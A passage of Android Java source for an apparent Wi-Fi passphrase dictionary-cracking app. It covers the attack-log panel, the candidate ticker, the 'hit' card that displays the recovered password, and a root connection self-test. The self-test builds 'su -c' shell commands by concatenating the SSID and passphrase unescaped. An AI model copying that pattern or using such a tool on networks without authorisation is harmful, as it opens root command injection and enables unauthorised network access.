        updateFlowHeader();
        // 切换后**回到最新**：折叠态只有几行高度，若停在中间会看到一段
        // 与当下无关的旧内容（用户报的「文字残留」观感来源之一）。
        streamAutoScroll = true;
        if (streamScroll != null) {
            streamScroll.post(() -> streamScroll.fullScroll(android.view.View.FOCUS_DOWN));
        }
        updateJumpLatest();
    }

    /** 折叠时只留几行；展开时约 240dp。高度作用在 ScrollView 上。 */
    private void applyStreamHeight() {
        if (connectStreamView == null || streamParams == null) return;
        // 没有可见日志时整块收起 —— 空闲状态由引导文案负责，不留空白区。
        boolean empty = streamBuffer.length() == 0;
        if (empty) {
            streamParams.height = 0;
            streamParams.weight = 0f;
        } else {
            streamParams.height = px(streamCollapsed ? STREAM_COLLAPSED_DP : STREAM_EXPANDED_DP);
            streamParams.weight = 0f;
        }
        /*
         * **不再给 TextView 设 maxLines / ellipsize。**
         *
         * 用户实测（2026-11-02）两件事都由它引起：
         *   ① 「小窗里滚不动」—— maxLines=4 + ellipsize=END 把 TextView 压成
         *      恰好 4 行高，ScrollView 里没有可滚内容，手势等于白滑；
         *   ② 「文字残留」—— 被裁掉的是**尾部**，所以小窗永远显示日志开头的
         *      几行（任务启动时的保活提示），后面的判定结论一条都看不到。
         *
         * 现在高度只由**容器**决定，TextView 完整渲染；由 ScrollView 负责滚动、
         * 由 streamAutoScroll 负责自动跟到底部。于是：
         *   · 小窗能看到**最新**几行；
         *   · 手指在小窗里可以往上滑看历史；
         *   · 原始证据一条都没裁掉。
         */
        if (connectStreamView != null) {
            connectStreamView.setMaxLines(Integer.MAX_VALUE);
            connectStreamView.setEllipsize(null);
        }
        // 高度加在**外层 wrap** 上（它挂在 LinearLayout 里，用 LinearLayout 参数），
        // streamScroll 在 FrameLayout 里始终 MATCH_PARENT 铺满。
        //
        // 踩过的坑：直接给 streamScroll 设 LinearLayout 参数，会因为
        // 它此刻的父容器是 FrameLayout 而抛 ClassCastException（测量期崩）。
        if (streamWrapView != null) {
            streamWrapView.setLayoutParams(streamParams);
            streamWrapView.setVisibility(empty ? View.GONE : View.VISIBLE);
        }
    }

    /**
     * 刷新「回到最新」按钮的可见性。
     *
     * 只在「用户在翻历史」且「底部确实有新内容」时露出。
     * 已经在底部就不显示 —— 没用的按钮只会挡视线。
     */
    private void updateJumpLatest() {
        if (jumpLatestBtn == null || streamScroll == null) return;
        android.view.View child = streamScroll.getChildAt(0);
        if (child == null) {
            jumpLatestBtn.setVisibility(View.GONE);
            return;
        }
        int bottom = streamScroll.getScrollY() + streamScroll.getHeight();
        boolean atBottom = bottom >= child.getMeasuredHeight() - px(24);
        // 自动跟随开着的时候也不需要它
        boolean show = !atBottom && !streamAutoScroll;
        jumpLatestBtn.setVisibility(show ? View.VISIBLE : View.GONE);
    }

    /** 刷新头部箭头与行数 */
    private void updateFlowHeader() {
        if (flowChevron != null) {
            // 折叠指示沿用最通用的语义（文件管理器 / 设置页都这样）：
            //   折叠 -> ▶ 朝右（"里面还有内容，点开"）
            //   展开 -> ▼ 朝下（"已经展开到这里了"）
            // 上一版用 ▼/▲ 朝上朝下，折叠态朝下很容易被读成"已经展开了"。
            flowChevron.setImageDrawable(new io.github.wlmosv_png.wpaforge.ui.StatusIcons(
                    streamCollapsed
                            ? io.github.wlmosv_png.wpaforge.ui.StatusIcons.Kind.CHEVRON_RIGHT
                            : io.github.wlmosv_png.wpaforge.ui.StatusIcons.Kind.CHEVRON_DOWN,
                    ACCENT));
            // 无障碍：读屏用户也要知道这个按钮干什么
            flowChevron.setContentDescription(streamCollapsed
                    ? L.s("展开日志", "Expand log") : L.s("收起日志", "Collapse log"));
        }
        if (flowCount != null) {
            int shown = 0;
            for (int i = 0; i < streamBuffer.length(); i++) {
                if (streamBuffer.charAt(i) == '\n') shown++;
            }
            int all = streamLines.size();
            if (shown <= 0) {
                flowCount.setText("");
            } else if (streamKeyOnly && all > shown) {
                // 缩在「关键」时把总量也报出来，用户知道还有多少被折叠着
                flowCount.setText(L.f("%d / %d 行", "%d / %d", shown, all));
            } else {
                flowCount.setText(L.f("%d 行", "%d lines", shown));
            }
        }
    }

    private void appendStream(String line) {
        appendStreamColored(line, TEXT_DIM);
    }

    /**
     * 往日志区追加一行。**每行带自己的颜色**。
     *
     * 旧实现是 streamBuffer.append(line) 之后
     * connectStreamView.setTextColor(最后一行颜色) —— 而那个 TextView
     * 承载整段文本，等于每次追加都把**整个日志区**染成最后一行的颜色。
     * 用户看到的「显示不好」就是这个（历史行的颜色不停被抹掉）。
     *
     * 现在每行 append 时打上自己的 ForegroundColorSpan，互不干扰。
     *
     * @param line  行内容（null 直接忽略）
     * @param color 这一行的颜色；为 0 时用默认灰
     */
    /**
     * 日志的一行（全量留存，含被当前筛选挡住的）。
     *
     * <p>改版前只有 {@code streamBuffer} 一个 Spannable —— 行是「写进去就没法再筛」的。
     * 现在留一份结构化副本：筛「关键 / 全部」时从它重建即可，
     * 顺便把原来那段「找截断点、逐 span 删除」的脆弱代码换成列表裁剪。
     */
    private static final class LogLine {
        final CharSequence text;
        final int color;
        final io.github.wlmosv_png.wpaforge.ui.LogFilter.Kind kind;
        final String dedupeKey;
        final int repeat;
        final CharSequence textTech;
        final long firstAtMs;
        final long lastAtMs;
        /** 结构化结果记录（1.9.66）；非空时按 StreamFormatter 渲染多行块。 */
        final io.github.wlmosv_png.wpaforge.ui.StreamFormatter.Record rec;

        LogLine(CharSequence text, int color, io.github.wlmosv_png.wpaforge.ui.LogFilter.Kind kind) {
            this(text, color, kind, null, 1, null, 0L, 0L, null);
        }
        LogLine(CharSequence text, int color, io.github.wlmosv_png.wpaforge.ui.LogFilter.Kind kind,
                String dedupeKey, int repeat) {
            this(text, color, kind, dedupeKey, repeat, null, 0L, 0L, null);
        }
        LogLine(CharSequence text, int color, io.github.wlmosv_png.wpaforge.ui.LogFilter.Kind kind,
                String dedupeKey, int repeat,
                CharSequence textTech, long firstAtMs, long lastAtMs) {
            this(text, color, kind, dedupeKey, repeat, textTech, firstAtMs, lastAtMs, null);
        }
        LogLine(CharSequence text, int color, io.github.wlmosv_png.wpaforge.ui.LogFilter.Kind kind,
                String dedupeKey, int repeat,
                CharSequence textTech, long firstAtMs, long lastAtMs,
                io.github.wlmosv_png.wpaforge.ui.StreamFormatter.Record rec) {
            this.text = text;
            this.color = color;
            this.kind = kind;
            this.dedupeKey = dedupeKey;
            this.repeat = repeat;
            this.textTech = textTech;
            this.firstAtMs = firstAtMs;
            this.lastAtMs = lastAtMs;
            this.rec = rec;
        }

        /** 按当前视图取文本。 */
        CharSequence shown(boolean tech) {
            return (tech && textTech != null) ? textTech : text;
        }
    }


    private void appendStreamColored(String line, int color) {
        appendStreamColored(line, color, null);
    }

    /**
     * 逐条候选结果专用入口：级别**定死成「原因」**（关键视图可见）。
     *
     * <p>这条线是运行中的心跳 —— 真实的判定结论文案五花八门
     * （回连 / 超时 / 早期失败 / 握手完成…），靠关键词认不全，
     * 所以在写入时就把级别定下来，别让筛选把"它在干活"的证据一起藏了。
     */
    private void appendStreamDetail(String line, int color) {
        appendStreamColored(line, color, io.github.wlmosv_png.wpaforge.ui.LogFilter.Kind.REASON);
    }

    /**
     * 逐条候选结果的**降噪入口**（P1b）。
     *
     * <p>与上一行同 {@code dedupeKey} 时不追加新行，而是把那一行替换成
     * 「原文本 ×N」—— 原始证据不丢（{@code streamLines} 仍逐条可回溯、
     * 文件日志逐条写入），只是**界面**不再被同一句话刷屏。
     *
     * @param dedupeKey 合并键（null = 不合并）
     */
    private void appendStreamDedup(String line, int color, String dedupeKey) {
        appendStreamDedup(line, color, dedupeKey, null);
    }

    /**
     * 逐条候选结果的**降噪入口**（含两层文本）。
     *
     * @param line     普通视图文本（人能读的）
     * @param textTech 技术详情版文本（含 attemptId / 哈希 / 归属来源），可为 null
     * @param dedupeKey 合并键（null = 不合并）；同键相邻行合并并累计 ×N 与时间跨度
     */
    private void appendStreamDedup(String line, int color, String dedupeKey,
                                   CharSequence textTech) {
        if (line == null) return;
        int c = (color == 0) ? TEXT_DIM : color;
        long now = System.currentTimeMillis();
        if (dedupeKey != null && !streamLines.isEmpty()) {
            LogLine last = streamLines.get(streamLines.size() - 1);
            if (dedupeKey.equals(last.dedupeKey)) {
                streamLines.set(streamLines.size() - 1, new LogLine(
                        last.text, last.color, last.kind, dedupeKey, last.repeat + 1,
                        last.textTech != null ? last.textTech : textTech,
                        last.firstAtMs > 0 ? last.firstAtMs : now, now));
                renderStream();
                return;
            }
        }
        streamLines.add(new LogLine(line, c,
                io.github.wlmosv_png.wpaforge.ui.LogFilter.Kind.REASON, dedupeKey, 1,
                textTech, now, now));
        while (streamLines.size() > MAX_LOG_LINES) streamLines.remove(0);
        renderStream();
    }

    /** 秒数格式化：<1s 用 0.1s 精度，>=1s 保留一位小数，>=10s 取整。 */
    private static String fmtSeconds(long ms) {
        if (ms < 0) return "—";
        if (ms < 950) return "0." + Math.max(1, ms / 100) + "s";
        double sec = ms / 1000.0;
        if (sec < 10) return String.format(java.util.Locale.US, "%.1fs", sec);
        return Math.round(sec) + "s";
    }

    /** 墙钟 HH:mm（合并行的时间跨度用）。 */
    private static String clockHm(long ms) {
        return new java.text.SimpleDateFormat("HH:mm", java.util.Locale.US)
                .format(new java.util.Date(ms));
    }

    private void appendStreamColored(String line, int color,
                                     io.github.wlmosv_png.wpaforge.ui.LogFilter.Kind forceKind) {
        if (line == null) return;
        int c = (color == 0) ? TEXT_DIM : color;
        io.github.wlmosv_png.wpaforge.ui.LogFilter.Kind kind = forceKind != null
                ? forceKind
                : io.github.wlmosv_png.wpaforge.ui.LogFilter.classify(line.toString());

        streamLines.add(new LogLine(line, c, kind));
        while (streamLines.size() > MAX_LOG_LINES) streamLines.remove(0);

        if (!io.github.wlmosv_png.wpaforge.ui.LogFilter.visible(kind, streamKeyOnly, streamDetailMode)) {
            // 被筛掉的行照样留在全量列表里，切「全部」时能看到
            updateFlowHeader();
            updateEmptyHint();
            return;
        }
        // 日志区只在**确实有可见内容**时展开。改版前它无条件占 340dp，
        // 空闲时那一大块空白比内容还显眼。
        boolean wasEmpty = streamBuffer.length() == 0;
        appendBuffer(line, c);
        if (wasEmpty) {
            applyStreamHeight();
            updateEmptyHint();
        }

        if (connectStreamView != null) {
            // 用 Spannable 版本 setText，TextView 直接吃 span。
            connectStreamView.setText(streamBuffer, android.widget.TextView.BufferType.SPANNABLE);
            updateFlowHeader();
            updateJumpLatest();
            if (streamAutoScroll && streamScroll != null) {
                streamScroll.post(() ->
                        streamScroll.fullScroll(android.view.View.FOCUS_DOWN));
            }
            flashLastLine();
        }
    }

    /** 正在闪的那一行的底色 span（同一时刻只留一个，日志刷得再快也不会堆）。 */
    private Object lastFlashSpan;

    /**
     * 刚追加的那一行闪一下再褪 —— 攻击流的「持续输出」手感。
     *
     * <p>攻击流是**一个 TextView + Spannable**（不是一行一个 View），所以这里用
     * 底色 span 做高亮：闪完把 span 摘掉。同一时刻只保留一个（新的把旧的摘掉），
     * 因此即使跑字典时日志刷得很快，开销也是有界的。
     */
    private void flashLastLine() {
        try {
            final android.text.Spannable buf = streamBuffer;
            final android.widget.TextView tv = connectStreamView;
            if (tv == null || buf.length() == 0) return;
            int end = buf.length();
            int start = end;
            while (start > 0 && buf.charAt(start - 1) != '\n') start--;
            if (end <= start) return;
            if (lastFlashSpan != null) buf.removeSpan(lastFlashSpan);
            // 记住这一发的 span 本体：日志刷得快时，上一发的延时回调可能晚到，
            // 比对身份就能避免它把**新**那一发的高光提前摘掉。
            final android.text.style.BackgroundColorSpan mine =
                    new android.text.style.BackgroundColorSpan(0x33FFB800);
            lastFlashSpan = mine;
            buf.setSpan(mine, start, end, android.text.Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
            tv.setText(buf, android.widget.TextView.BufferType.SPANNABLE);
            tv.postDelayed(() -> {
                try {
                    if (lastFlashSpan == mine) {
                        buf.removeSpan(lastFlashSpan);
                        lastFlashSpan = null;
                        if (connectStreamView != null) {
                            connectStreamView.setText(buf,
                                    android.widget.TextView.BufferType.SPANNABLE);
                        }
                    }
                } catch (Throwable ignored) {}
            }, fxDur(340L));
        } catch (Throwable ignored) {}
    }

    private void appendBuffer(CharSequence line, int color) {
        int start = streamBuffer.length();
        streamBuffer.append(line).append('\n');
        streamBuffer.setSpan(
                new android.text.style.ForegroundColorSpan(color),
                start, streamBuffer.length(),
                android.text.Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
    }

    /** 结果色调 → 具体颜色（唯一映射，避免各处硬编码）。 */
    private int colorForTone(io.github.wlmosv_png.wpaforge.ui.ResultCopy.Tone t) {
        if (t == null) return AmberTheme.TEXT_DIM;
        switch (t) {
            case OK: return OK_GREEN;
            case PROVEN: return DANGER;
            case SUSPECTED: return AmberTheme.ORANGE;
            case WARN: return AmberTheme.WARN;
            case ENV: return AmberTheme.ENV_TONE;
            case NEUTRAL:
            default: return AmberTheme.TEXT_DIM;
        }
    }

    /**
     * 追加一条**结构化结果记录**（1.9.66）。相邻同键（类别+reason）合并，
     * 但保留候选序号范围，不丢独立尝试身份；渲染走 StreamFormatter。
     */
    private void appendResultRecord(io.github.wlmosv_png.wpaforge.ui.ResultCategory.Kind kind,
                                    String reason, int idx, long ms, long now,
                                    String attemptId,
                                    io.github.wlmosv_png.wpaforge.audit.CrackEngine.Verdict v,
                                    io.github.wlmosv_png.wpaforge.audit.EvidenceGrade.Level g,
                                    String source, int color) {
        if (kind == null) return;
        long t = now > 0 ? now : System.currentTimeMillis();
        String key = io.github.wlmosv_png.wpaforge.ui.StreamFormatter.mergeKey(kind, reason);
        io.github.wlmosv_png.wpaforge.ui.StreamFormatter.Record nr =
                new io.github.wlmosv_png.wpaforge.ui.StreamFormatter.Record(
                        kind, reason, idx, ms, t, attemptId,
                        v == null ? "" : v.name(), g == null ? "" : g.name(), source);
        if (!streamLines.isEmpty()) {
            LogLine last = streamLines.get(streamLines.size() - 1);
            if (last.rec != null && key.equals(last.dedupeKey)) {
                last.rec.absorb(nr);
                renderStream();
                return;
            }
        }
        streamLines.add(new LogLine("", color,
                io.github.wlmosv_png.wpaforge.ui.LogFilter.Kind.REASON, key, 1,
                null, t, t, nr));
        while (streamLines.size() > MAX_LOG_LINES) streamLines.remove(0);
        renderStream();
    }

    /** 按当前筛选从全量列表重建可见日志。切筛选、清空、回到本页时调用。 */
    private void renderStream() {
        streamBuffer.clear();
        streamBuffer.clearSpans();
        boolean zh = L.isZh();
        // 1.9.68：相邻两条**同键**记录（类别+reason 相同）只打一次事实行。
        // 之前每条都跟一句「这条没有连上，继续尝试下一条。」，
        // 连续未命中时同一句话会连着出现好几次（真机截图复现）。
        String lastFactKey = null;
        for (LogLine l : streamLines) {
            if (!io.github.wlmosv_png.wpaforge.ui.LogFilter.visible(l.kind, streamKeyOnly, streamDetailMode)) continue;
            if (l.rec != null) {
                StringBuilder sb = new StringBuilder(
                        io.github.wlmosv_png.wpaforge.ui.StreamFormatter.mainLine(l.rec, zh));
                boolean sameAsPrev = l.dedupeKey != null && l.dedupeKey.equals(lastFactKey);
                if (!sameAsPrev) {
                    sb.append('\n').append(
                            io.github.wlmosv_png.wpaforge.ui.StreamFormatter.factLine(l.rec, zh));
                    lastFactKey = l.dedupeKey;
                }
                if (streamDetailMode) {
                    sb.append('\n').append(
                            io.github.wlmosv_png.wpaforge.ui.StreamFormatter.detailLine(l.rec, zh));
                }
                appendBuffer(sb, l.color);
                continue;
            }
            lastFactKey = null;
            CharSequence body = l.shown(streamKeyOnly);
            if (l.repeat > 1) {
                StringBuilder sb = new StringBuilder(body);
                sb.append("   ×").append(l.repeat);
                if (l.firstAtMs > 0) {
                    sb.append("  ").append(clockHm(l.firstAtMs));
                    if (l.lastAtMs > l.firstAtMs) sb.append("–").append(clockHm(l.lastAtMs));
                }
                appendBuffer(sb, l.color);
            } else {
                appendBuffer(body, l.color);
            }
        }
        if (connectStreamView != null) {
            connectStreamView.setText(streamBuffer, android.widget.TextView.BufferType.SPANNABLE);
        }
        updateFlowHeader();
        updateJumpLatest();
        applyStreamHeight();
        updateEmptyHint();
        if (streamAutoScroll && streamScroll != null) {
            streamScroll.post(() ->
                    streamScroll.fullScroll(android.view.View.FOCUS_DOWN));
        }
    }


    /**
     * 攻击流工具条的筛选胶囊（1.9.68 统一规格）。
     *
     * <p>四个胶囊（关键/全部/详情/清空）必须**同高、同内边距、同圆角、同间距**，
     * 否则右侧看起来就是一堆零散按钮。固定高度 30dp，文字垂直居中。
     */
    private TextView makeFlowChip(String label, Runnable onClick) {
        TextView t = new TextView(this);
        t.setText(label);
        t.setTextSize(AmberTheme.FS_SMALL);
        t.setGravity(Gravity.CENTER);
        t.setSingleLine(true);
        t.setMinHeight(0);
        t.setMinimumHeight(0);
        t.setPadding(px(8), 0, px(8), 0);
        t.setBackground(roundBg(AmberTheme.CARD_2, AmberTheme.RADIUS_CHIP));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, Math.round(30 * dp));
        lp.rightMargin = px(6);
        t.setLayoutParams(lp);
        t.setClickable(true);
        t.setFocusable(true);
        if (onClick != null) t.setOnClickListener(v -> onClick.run());
        return t;
    }

    /** 日志分级 chip 的选中态 */
    private void styleFlowChips() {
        if (chipKey == null || chipAll == null) return;
        chipKey.setTextColor(streamKeyOnly ? ACCENT : TEXT_DIM);
        chipKey.setBackground(roundBg(
                streamKeyOnly ? AmberTheme.ACCENT_BG : AmberTheme.CARD_2,
                AmberTheme.RADIUS_CHIP));
        chipAll.setTextColor(streamKeyOnly ? TEXT_DIM : ACCENT);
        chipAll.setBackground(roundBg(
                streamKeyOnly ? AmberTheme.CARD_2 : AmberTheme.ACCENT_BG,
                AmberTheme.RADIUS_CHIP));
        if (chipDetail != null) {
            chipDetail.setTextColor(streamDetailMode ? ACCENT : TEXT_DIM);
            chipDetail.setBackground(roundBg(
                    streamDetailMode ? AmberTheme.ACCENT_BG : AmberTheme.CARD_2,
                    AmberTheme.RADIUS_CHIP));
        }
    }

    /** 刷新「正在试」区：当前候选等宽大字，上面两条淡出 */
    private void renderCandidates() {
        if (candBox == null || candRoll == null) return;
        String cur = candTicker.current();
        if (cur == null) {
            candBox.setVisibility(View.GONE);
            return;
        }
        candBox.setVisibility(View.VISIBLE);
        candRoll.setCandidate(cur);
        java.util.List<String> prev = candTicker.previous(2);
        StringBuilder sb = new StringBuilder();
        for (String p : prev) {
            if (sb.length() > 0) sb.append('\n');
            sb.append(p);
        }
        candPrev.setText(sb.toString());
        candPrev.setVisibility(sb.length() == 0 ? View.GONE : View.VISIBLE);
    }

    /**
     * 命中卡片 —— 整个产品的巅峰时刻。
     *
     * <p>改版前「命中」只是日志里的一行绿字。现在给它一块卡：
     * 口令等宽大字 + 一键复制 + 证据与位置。
     */
    private void showHitCard(String password, long ms, String detail) {
        if (hitCard == null || hitPw == null) return;
        String ssid = targetNet == null ? "" : targetNet.displayName();
        Object tag = hitCard.getTag();
        if (tag instanceof TextView) {
            ((TextView) tag).setText(L.s("⚡ 命中 · ", "★ HIT · ") + ssid);
        }
        hitPw.setText(password == null ? "" : password);
        // 1.9.68：命中卡只写**用户该看的**：一句结论 + 耗时 + 第几条。
        // 原先把引擎 detail 原样贴在卡片里（会带出 "via: status"、"handshake completed
        // and IP obtained" 这类英文技术串），普通用户读不懂，像调试输出。
        // 技术细节仍在攻击流「详情」与审计页里。
        StringBuilder meta = new StringBuilder();
        meta.append(L.s("已确认密码正确，连接验证成功。", "Verified: connected successfully."));
        if (ms > 0) {
            meta.append(" · ").append(ms).append("ms");
        }
        if (lastTotal > 0) {
            // lastTested 是「命中之前已完成的条数」，命中那条自己是第 +1 条
            // （onProgress 在命中那条上不会被调用，所以它没被计入）。
            // 2026-10-24 排查时就是这里先把我误导了一次：卡片写「第 10」，
            // 而字典里第 10 条是 trustno1、第 11 条才是命中的那条。
            meta.append(L.s(" · 第 ", " · #")).append(lastTested + 1)
                    .append(" / ").append(lastTotal).append(L.s(" 条", ""));
        }
        hitMeta.setText(meta.toString());
        hitCard.setVisibility(View.VISIBLE);
        // 命中时把日志展开到「关键」，让上下文里的任务节点一起出现
        if (streamCollapsed) toggleStream();
    }

    /** 开始一次新的破解：清掉上一轮的候选窗口与命中卡片 */
    private void resetCrackHud() {
        candTicker.clear();
        if (candBox != null) candBox.setVisibility(View.GONE);
        if (hitCard != null) hitCard.setVisibility(View.GONE);
        if (candRoll != null) candRoll.setCandidateInstant("");
        if (candPrev != null) candPrev.setText("");
        lastTested = 0;
        lastTotal = 0;
    }

    /** 最多保留的日志行数 */
    private static final int MAX_LOG_LINES = 400;

    /** 数一下当前有多少行（按 \n 计） */
    private static int countLines(CharSequence s) {
        int n = 0;
        for (int i = 0; i < s.length(); i++) {
            if (s.charAt(i) == '\n') n++;
        }
        return n;
    }

    // ---------------- 设置页 ----------------

    /**
     * 连接自测：真的发一次连接命令，把每一层判据的结果都打出来。
     *
     * 用户反馈「正确密码连不上 / 判不出」时，光看结果分不清是
     * 「命令没发出去」「连上了但没识别到」还是「根本没连上」。
     * 这里逐层报告，一次就能定位。
     */
    private void showConnTestDialog() {
        final NetDialog dlg = new NetDialog(this,
                L.s("连接自测", "Connection test"),
                L.s("输入一个你能确认密码的 WiFi，点测试。\n"
                        + "会真的发起一次连接（会短暂切换网络）。\n"
                        + "测试会临时改动目标网络的已保存配置 —— 开始前先登记原配置，"
                        + "结束（含失败/中断）后自动还原并读回验证；登记不到就拒绝执行。",
                        "Enter a Wi-Fi whose passphrase you know.\n"
                                + "It really connects once (briefly switching networks).\n"
                                + "It temporarily replaces the target's saved config: the original is "
                                + "snapshotted first and restored (with read-back) afterwards; "
                                + "if it cannot be snapshotted the test is refused."));
        final android.widget.EditText ssidIn = dlg.addField(
                L.s("SSID（网络名）", "SSID"), "");
        final android.widget.EditText pwIn = dlg.addField(
                L.s("密码", "Passphrase"), "");
        dlg.setPositive(L.s("开始测试", "Test"), (d) -> {
            String ssid = ssidIn.getText().toString().trim();
            String pw = pwIn.getText().toString();
            if (ssid.isEmpty() || pw.length() < 8) {
                android.widget.Toast.makeText(this,
                        L.s("请填写正确的 SSID 和密码（8-63 位）",
                                "Enter a valid SSID and passphrase (8-63 chars)"),
                        android.widget.Toast.LENGTH_SHORT).show();
                return;
            }
            runConnTest(ssid, pw);
        });
        dlg.setNegative(L.s("取消", "Cancel"), null);
        dlg.show();
    }

    /**
     * 分步连接自测：把整条链路拆成 6 步，每步给结论。
     *
     * 用户报障时最需要的是「卡在哪一步」，而不是一个笼统的成败。
     * 这个实现不做任何推断，只如实报告每一步命令的输出。
     */
    private void runConnTest(final String ssid, final String pass) {
        final int m = Prefs.mode(this);
        new Thread(() -> {
            final StringBuilder sb = new StringBuilder();
            sb.append("目标: ").append(ssid).append("\n");
            sb.append("模式: ").append(modeName(m)).append("\n");
            sb.append("密码长度: ").append(pass.length()).append("\n\n");

            // 构造 shell 通道（只有 Root）
            io.github.wlmosv_png.wpaforge.audit.CrackEngine.ShellChannel sh =
                    new io.github.wlmosv_png.wpaforge.audit.CrackEngine.ShellChannel() {
                        @Override public String exec(String cmd, long timeoutMs) {
                            return io.github.wlmosv_png.wpaforge.audit.RootProber
                                    .exec(null, new String[]{"su", "-c", cmd}, timeoutMs);
                        }
                        @Override public String name() { return "Root"; }
                    };

            // ── 步骤 1：权限 ──
            sb.append(L.s("【1/6】权限检查\n", "[1/6] Permissions\n"));
            boolean fl = checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION)
                    == PackageManager.PERMISSION_GRANTED;
            sb.append("  定位: ").append(fl ? "✓" : "✗（会影响扫描与 SSID 读取）").append('\n');
            if (Build.VERSION.SDK_INT >= 33) {
                boolean nw = checkSelfPermission("android.permission.NEARBY_WIFI_DEVICES")
                        == PackageManager.PERMISSION_GRANTED;
                sb.append("  附近设备: ").append(nw ? "✓" : "✗（Android 13+ 扫描必需）").append('\n');
            }
            boolean locSwStep1 = scanner == null || scanner.isLocationEnabled();
            sb.append("  定位开关: ").append(locSwStep1
                    ? "✓"
                    : "✗（关着时扫描一定是空的，只给权限没用）").append('\n');

            // ── 步骤 2：通道 ──
            sb.append(L.s("\n【2/6】执行通道\n", "\n[2/6] Channel\n"));
            {
                String probe = null;
                try { probe = sh.exec("cmd wifi status", 8000); } catch (Throwable t) {
                    sb.append("  ✗ exec 异常: ").append(t.getClass().getSimpleName()).append('\n');
                }
                if (probe == null || probe.trim().isEmpty()) {
                    sb.append(L.s("  ✗ cmd wifi status 无输出 —— 通道没通，后面必然失败。\n",
                            "  x cmd wifi status returned nothing - channel is dead.\n"));
                    sb.append(L.s("     请确认设备已 root，且本应用已获得 su 授权。\n",
                            "     Make sure the device is rooted and this app has su access.\n"));
                } else {
                    sb.append("  ✓ cmd wifi status 可用\n");
                }
            }

            // ── 保护（最终审计 P0-1）：步骤 3 会**改动目标网络配置**，
            //    所以先走 R11 同一套机制：登记原配置（netId + 加密后的原口令）→ 落盘 →
            //    过 fail-closed 闸门。任何一项不成立就**禁止本次自测**并说明原因。
            final String testTaskId = "selftest-" + System.currentTimeMillis();
            io.github.wlmosv_png.wpaforge.audit.RestoreJournal.Entry guardEntry = null;
            {
                sb.append(L.s("\n【保护】登记目标原始配置（结束时会自动还原并读回验证）\n",
                        "\n[guard] snapshotting target config (auto-restored afterwards)\n"));
                try {
                    io.github.wlmosv_png.wpaforge.audit.RestoreRunner.Block blk =
                            io.github.wlmosv_png.wpaforge.audit.RestoreRunner
                                    .checkNewTask(testTaskId, ssid);
                    io.github.wlmosv_png.wpaforge.audit.ConfigRestorer.Snapshot snap =
                            io.github.wlmosv_png.wpaforge.audit.ConfigRestorer.snapshot(
                                    testTaskId, ssid, null, "wpa2", testTaskId);
                    boolean saved = !blk.blocked
                            && io.github.wlmosv_png.wpaforge.audit.RestoreJournal.save(snap.entry);
                    sb.append("  ").append(io.github.wlmosv_png.wpaforge.audit.ConfigRestorer
                            .describe(snap.entry)).append('\n');
                    io.github.wlmosv_png.wpaforge.audit.RestoreGuard.Decision d =
                            io.github.wlmosv_png.wpaforge.audit.RestoreGuard.decide(
                                    snap.facts(false, saved,
                                            io.github.wlmosv_png.wpaforge.audit
                                                    .RestoreJournal.pendingUnknown(),
                                            io.github.wlmosv_png.wpaforge.audit
                                                    .RestoreJournal.pendingCount()));
                    if (d.proceed) {
                        guardEntry = snap.entry;
                        sb.append(L.s("  ✓ 已登记，测试结束后自动还原\n",
                                "  ✓ snapshotted; will restore after the test\n"));
                    } else {
                        sb.append(L.s("  ✗ 无法保证能还原，已禁止本次自测（不执行任何写操作）: ",
                                        "  x cannot guarantee restore - self-test refused (no writes): "))
                                .append(io.github.wlmosv_png.wpaforge.audit.RestoreGuard.describe(d))
                                .append('\n');
                    }
                } catch (Throwable t) {
                    guardEntry = null;
                    sb.append(L.s("  ✗ 登记异常，已禁止本次自测: ", "  x snapshot threw - refused: "))
                            .append(t.getClass().getSimpleName()).append('\n');
                }
            }

            if (sh != null && guardEntry != null) {
                try {
                // ── 步骤 3：清配置 ──
                sb.append(L.s("\n【3/6】清除目标旧配置\n", "\n[3/6] Clear stale config\n"));
                String before = null;
                try { before = sh.exec("cmd wifi list-networks", 5000); } catch (Throwable ignored) {}
                long staleId = io.github.wlmosv_png.wpaforge.audit.ListNetworksParser
                        .findNetId(before, ssid);
                sb.append(L.s("  清除前: ", "  before: "))
                        .append(staleId >= 0 ? ("netId=" + staleId) : L.s("无旧配置", "none")).append('\n');
                if (staleId >= 0) {
                    try { sh.exec("cmd wifi forget-network " + staleId, 4000); } catch (Throwable ignored) {}
                    try { Thread.sleep(700); } catch (InterruptedException ignored) {}
                    String after = null;
                    try { after = sh.exec("cmd wifi list-networks", 5000); } catch (Throwable ignored) {}
                    long still = io.github.wlmosv_png.wpaforge.audit.ListNetworksParser
                            .findNetId(after, ssid);
                    sb.append(L.s("  清除后: ", "  after: "))
                            .append(still < 0 ? "✓ 已清干净" : ("✗ 仍然存在 netId=" + still)).append('\n');
                }

                // ── 步骤 4：断开当前 ──
                sb.append(L.s("\n【4/6】断开当前连接\n", "\n[4/6] Drop current link\n"));
                String st0 = null;
                try { st0 = sh.exec("cmd wifi status", 6000); } catch (Throwable ignored) {}
                String cur = io.github.wlmosv_png.wpaforge.audit.StatusParser.currentSsid(st0);
                sb.append(L.s("  当前连着: ", "  now connected to: "))
                        .append(cur == null ? L.s("（无）", "(none)") : cur).append('\n');
                if (ssid.equals(cur)) {
                    sb.append(L.s("  目标 = 当前连接，先断开…\n", "  target == current link, dropping...\n"));
                    try { sh.exec("cmd wifi set-wifi-enabled disabled", 8000); } catch (Throwable ignored) {}
                    try { Thread.sleep(1500); } catch (InterruptedException ignored) {}
                    try { sh.exec("cmd wifi set-wifi-enabled enabled", 8000); } catch (Throwable ignored) {}
                    try { Thread.sleep(2500); } catch (InterruptedException ignored) {}
                    String st1 = null;
                    try { st1 = sh.exec("cmd wifi status", 6000); } catch (Throwable ignored) {}
                    String cur1 = io.github.wlmosv_png.wpaforge.audit.StatusParser.currentSsid(st1);
                    sb.append(L.s("  断开后: ", "  after drop: "))
                            .append(cur1 == null ? L.s("（无）", "(none)") : cur1).append('\n');
                }

                // ── 步骤 5：发命令 ──
                sb.append(L.s("\n【5/6】发起连接\n", "\n[5/6] Connect\n"));
                String cmdOut = null;
                try {
                    cmdOut = sh.exec("cmd wifi connect-network " + ssid + " wpa2 " + pass, 15000);
                } catch (Throwable t) {
                    sb.append("  ✗ 命令异常: ").append(t.getClass().getSimpleName()).append('\n');
                }
                sb.append(L.s("  命令输出: ", "  output: "))
